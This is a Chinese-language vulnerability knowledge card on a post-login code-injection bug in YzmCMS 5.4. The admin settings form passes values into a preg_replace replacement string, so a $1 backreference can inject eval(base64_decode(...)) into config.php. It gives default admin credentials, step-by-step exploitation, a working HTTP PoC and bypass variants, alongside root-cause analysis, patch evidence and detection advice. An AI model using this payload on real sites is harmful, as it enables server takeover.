---
id: web-php-rce-preg-replace-replacement-backreference-config-inject
title: 后台配置保存用 preg_replace 重写 config.php：替换值未转义 $1 与逗号，借反引用闭合引号插入 eval 执行
type: scenario
domain: web
path: web/php/rce
technique: preg-replace-replacement-backreference-config-file-injection
tags:
- php
- yzmcms
- preg-replace
- backreference
- config-injection
- eval
- admin
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
affected_versions: '5.4'
verification:
  verified_by: V1217
  verified_at: '2026-12-14T05:32:33+08:00'
  notes: 已对照原文与11张截图核对：save()四键白名单、safe_replace过滤集、set_config正则与替换串、$1反引用payload、写入config.php的eval片段、页面输出123、5.5补丁移除逗号和$均一致；affected_versions=5.4为原文明确；未复现
url: /docs/web/php/rce/web-php-rce-preg-replace-replacement-backreference-config-inject/
draft: false
kb_aliases:
- preg_replace 替换串注入
- $1 反引用闭合引号
- 配置文件 eval 注入
- YzmCMS 后台 getshell
- set_config 代码注入
- safe_replace 漏过滤 $ 和逗号
---

## 一句话结论

YzmCMS 后台「系统设置-附加设置」保存时，只把 `site_theme/watermark_enable/watermark_name/watermark_position` 四个键经 `safe_replace` 后交给 `set_config()`；`set_config` 用 `preg_replace` 把 `config.php` 中对应行重写为 `'key' => ${1}<值>${2}${3},`，而替换串里的 `$1`/`${1}` 是正则反向引用。攻击者提交的值里写 `$1` 会重新插入被捕获的单引号、写逗号可追加新的数组元素，于是 `'watermark_name' => 'mark.png',eval(base64_decode('...')),'',` 被写入配置文件，之后任意请求加载 `config.php` 时 `eval` 执行，实现后台 getshell。

## 原理

- **入口与过滤**：`application/admin/controller/system_manage.class.php` 的 `save()` 遍历 POST，仅当键属于 `site_theme/watermark_enable/watermark_name/watermark_position` 时，值经 `safe_replace(trim($value))` 后放入 `$arr` 传给 `set_config($arr)`；其他键只更新数据库。`safe_replace` 会删掉 `%20`、`%27`、`%2527`、`*`、`"`、`'`、`;`、`{}`、`\`，并把 `<`/`>` 转实体，但没有过滤 `$`、`,`、`(`、`)`。
- **preg_replace 的替换串语义**：`set_config` 为每个键构造 `$pattern = "/'key'\s*=>\s*([']?)[^']*([']?)(\s*),/is"`、`$replacement = "'key' => \${1}".$v."\${2}\${3},"`。在 `preg_replace` 的替换串中，`$1` 与 `${1}` 都表示第 1 个捕获组（此处置是原值开头的单引号），会被替换成该捕获内容。
- **借反向引用注入**：攻击者把值写成 `mark.png$1,eval(base64_decode($1...==$1)),$1`。`$1` 被替换成单引号后，最终写入行变成 `'watermark_name' => 'mark.png',eval(base64_decode('...')),'',`——单引号闭合后，逗号把 `eval(...)` 变成数组里的一个额外元素；配置文件是 `return array(...)` 形式，PHP 在 include 时会对数组元素表达式求值，`eval` 立即执行。
- **绕过字符过滤**：`safe_replace` 禁止 `;`、引号、`<>`、花括号，所以 PHP 代码用 `base64_decode` 编码后传入，payload 本体只含字母数字与 `==`；需要的引号与分隔符全部通过 `$1` 反引用和未过滤的逗号/括号生成。
- **补丁佐证**：5.5 版本在 `set_config` 循环里新增 `$v = str_replace(array(',','$'), '', $v);`，恰好移除注入所需的两个字符，证明根因就是“值被当作替换串的一部分且未转义”。
- **为什么成立**：`preg_replace` 的替换串不是纯文本——其中的 `$n`/`${n}` 有特殊语义；把用户输入拼进替换串，等价于让用户控制“如何引用捕获组”，从而能凭空生成引号等被过滤的字符。

## 触发条件

- 目标为 YzmCMS 5.4（默认后台口令 `yzmcms/yzmcms`），且 `common/config/config.php` 对 Web 进程可写。
- 攻击者能进入后台「系统设置」并提交附加设置（水印名称等四个白名单键之一）。
- `safe_replace` 未过滤 `$` 与逗号（未打 5.5 补丁），`set_config` 直接把值拼进 `preg_replace` 替换串。
- 配置文件会在后续请求中被 include（本 CMS 每个请求都加载）。

## 利用步骤

1. 用默认口令 `yzmcms/yzmcms` 登录后台，进入「系统设置 → 附加设置」。
2. 构造 payload：把要执行的 PHP 代码 base64 编码（如 `system('echo 123');` → `c3lzdGVtKCdlY2hvIDEyMycpOw==`），再按替换串语法写成 `mark.png$1,eval(base64_decode($1<base64>$1)),$1`。
3. 把 payload 填入「水印图片名称」等白名单字段并保存。
4. `set_config` 重写 `common/config/config.php`，写入 `'watermark_name' => 'mark.png',eval(base64_decode('...')),'',`。
5. 访问任意页面触发配置加载，`eval` 执行，命令回显（原文 `echo 123` 在页面顶部输出 123）。

## PoC

```http
POST /admin/system_manage/save.html HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Cookie: <后台会话>

dosubmit=1&watermark_name=mark.png$1,eval(base64_decode($1c3lzdGVtKCdlY2hvIDEyMycpOw==$1)),$1
```

写入后的 `common/config/config.php` 片段：

```php
'watermark_name' => 'mark.png',eval(base64_decode('c3lzdGVtKCdlY2hvIDEyMycpOw==')),'',
```

说明：`$1` 在 `preg_replace` 替换串中被替换为捕获的单引号，最终形成 `'mark.png',eval(...),'',`；原文截图展示了配置文件写入与页面输出 `123`。字段名/路径以目标版本为准。

## 变体与关联

- 同层配置写 RCE（不同机制）：[[web-php-rce-seacms-admin-config-mark-quote-escape-inversion-php-write]]（addslashes 后删引号造成转义反转）、[[web-php-rce-phpcms-block-template-cache-write-include]]（模板缓存写入后 include）、[[web-php-rce-nzcms-wxpay-config-const-injection-webshell]]（配置常量注入）。
- preg_replace 相关：[[web-php-rce-preg-replace-e-modifier-case-insensitive-blacklist-bypass]]、[[web-php-rce-phpmyadmin-cve-2016-5734-find-replace-preg-replace-e]] 利用的是 `/e` 修饰符；本卡利用的是替换串反向引用 `$1`，即使没有 `/e` 也能注入代码。
- 变体：`$1` 也可写成 `${1}`；若 `$` 被过滤可尝试其它反引用/编码路径；若逗号被过滤，可改用其它能闭合表达式结构的字符。
- 边界：已打补丁（移除 `$` 与逗号）、配置文件不可写、值经过 `addslashes`/转义后再拼替换串、或配置不落盘仅存数据库时失效。

## 检测与防御

- 不要用 `preg_replace` 的替换串承载用户输入；改用回调或先转义替换串中的 `$`、`\`（`preg_quote` 不适用于替换串，应显式转义 `$` 与反斜杠），或使用模板/结构化配置写入。
- 配置值严格白名单：只允许文件名/枚举值等预期字符集，长度受限；过滤 `$`、`,`、括号等替换串/代码拼接敏感字符。
- 配置文件权限最小化（Web 进程不可写或写入后不可执行），后台口令强制改默认值。
- 检测：`config.php` 被运行期修改（哈希对比）；配置值中出现 `$1`、`eval`、`base64_decode`；后台保存请求参数含 `$` 与逗号组合；页面输出异常（命令回显）与配置文件语法变化。
